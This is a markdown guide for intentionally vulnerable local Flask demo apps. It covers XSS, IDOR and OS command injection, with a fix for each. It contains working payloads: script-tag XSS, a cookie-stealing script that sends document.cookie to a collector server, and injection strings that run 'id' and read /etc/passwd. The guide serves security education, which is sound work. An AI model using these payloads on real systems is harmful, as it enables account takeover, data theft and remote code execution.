# Vulnerability Testing — Quick Guide (local only)

Intentional, clearly-marked vulnerabilities for security testing / education.
**Do NOT ship.** Two apps are covered:

- **flask-poc** — a standalone single-file app (`flask-poc/app.py`), port **5001**
- **Flaskr tutorial** — the bundled blog (`examples/tutorial`), port **5000**

## 1. Start the apps

**flask-poc (most vulns, curl-friendly):**

```bash
cd /Users/apple/Documents/deepika/Tokenizer/Flaskk/flask/flask-poc
python3 -m venv ../.venv && source ../.venv/bin/activate
python -m pip install flask
python app.py                 # http://127.0.0.1:5001
```

**Flaskr tutorial (for the stored-XSS blog demo):**

```bash
cd /Users/apple/Documents/deepika/Tokenizer/Flaskk/flask/examples/tutorial
source .venv/bin/activate     # (create + `pip install -e .` if missing)
flask --app flaskr init-db
flask --app flaskr run        # http://127.0.0.1:5000
```

---

## 2. CWE-79 — Cross-Site Scripting (Reflected + Stored)

**flask-poc — reflected** (`host`/`name` reflected into raw HTML):

```bash
curl -G 'http://127.0.0.1:5001/xss' --data-urlencode "name=<script>alert(1)</script>"
```

**flask-poc — stored** (payload saved, fires for every visitor):

```bash
curl -d "text=<script>alert(1)</script>" http://127.0.0.1:5001/comment
curl http://127.0.0.1:5001/comment
```

**Cookie theft (real browser needed — curl doesn't run JS):**

```bash
python3 -m http.server 9999    # attacker collector (free port, NOT 8000/9000)
curl -d "text=<script>new Image().src='http://127.0.0.1:9999/steal?c='+document.cookie</script>" http://127.0.0.1:5001/comment
# browser: open /login then /comment  → stolen cookie prints in the collector log
```

**Flaskr — stored** (post body rendered with `| safe`): register + log in, create a
post with body `<script>alert(1)</script>`; it renders raw on the index page.

Expected: the raw `<script>` is returned (not `&lt;script&gt;`) → XSS confirmed.

> Flaw: `flask-poc/app.py` (`/xss`, `/comment` — raw f-string HTML; `/login` sets a
> JS-readable cookie) and `examples/tutorial/flaskr/templates/blog/index.html`
> (`{{ post['body'] | safe }}`).
> Fix = escape output (`markupsafe.escape`, remove `| safe`) + `HttpOnly` cookies.

---

## 3. CWE-639 — Authorization Bypass Through User-Controlled Key (IDOR)

Log in as one user, then change the `id` in the URL to read another user's data.
No ownership check.

```bash
curl -c c.txt "http://127.0.0.1:5001/account/login?user=1"   # log in as alice (uid=1)
curl -b c.txt "http://127.0.0.1:5001/account/1"              # your own — OK
curl -b c.txt "http://127.0.0.1:5001/account/2"              # bob's — BYPASS
for id in 1 2 3; do curl -s -b c.txt "http://127.0.0.1:5001/account/$id"; echo; done  # dump all
```

Expected: `/account/2` returns `"owner": "bob"` (email, balance, SSN) while your
cookie is `uid=1` → horizontal authorization bypass confirmed.

> Flaw: `flask-poc/app.py` (`/account/<id>` — returns any account by URL `id` with
> no check against the `uid` cookie).
> Fix = `if id != int(request.cookies.get("uid", -1)): abort(403)`.

---

## 4. CWE-78 — OS Command Injection

The `/ping` endpoint builds a shell command from `host` and runs it with
`shell=True`. Shell metacharacters (`;`, `|`, `&&`, `$()`) are interpreted, so you
can run **arbitrary commands on the server**.

```bash
curl "http://127.0.0.1:5001/ping?host=127.0.0.1"             # normal
curl "http://127.0.0.1:5001/ping?host=127.0.0.1;id"          # -> uid=...(user)
curl -G "http://127.0.0.1:5001/ping" --data-urlencode "host=;cat /etc/passwd"
```

Expected: the response `stdout` contains your injected command's output
(`uid=501(...)`, `/etc/passwd` contents, etc.) → RCE confirmed.

> Flaw: `flask-poc/app.py` (`/ping` — `f"ping -c 1 {host}"` run with `shell=True`).
> Fix = `subprocess.run(["ping","-c","1",host], shell=False, timeout=5)` + validate `host`.

---

## Summary — endpoints & affected files

| CWE | Vulnerability | Endpoint | Affected files |
|-----|---------------|----------|----------------|
| 79  | Reflected XSS | `GET /xss?name=<payload>` | `flask-poc/app.py` (`reflected_xss`) |
| 79  | Stored XSS | `POST /comment` | `flask-poc/app.py` (`stored_xss`, `/login`) |
| 79  | Stored XSS (blog) | post body | `examples/tutorial/flaskr/templates/blog/index.html` (`\| safe`) |
| 639 | IDOR (user-controlled key) | `GET /account/<id>` | `flask-poc/app.py` (`get_account`, `/account/login`) |
| 78  | OS Command Injection | `GET /ping?host=<payload>` | `flask-poc/app.py` (`ping`) |

All are marked with `INTENTIONAL VULNERABILITY` comments in the source.

## Cleanup / safety

- These are **intentional, local-only** test flaws. Never deploy them.
- `/ping` is **remote code execution** — if you expose it (e.g. via ngrok), run it
  inside the throwaway Docker container (`flask-poc/Dockerfile`) so commands land in
  the container, not your Mac. Keep it off any shared network otherwise.
- To remove a vuln: delete its route/function in `flask-poc/app.py` (and for the
  Flaskr blog, remove `| safe` in `blog/index.html`).
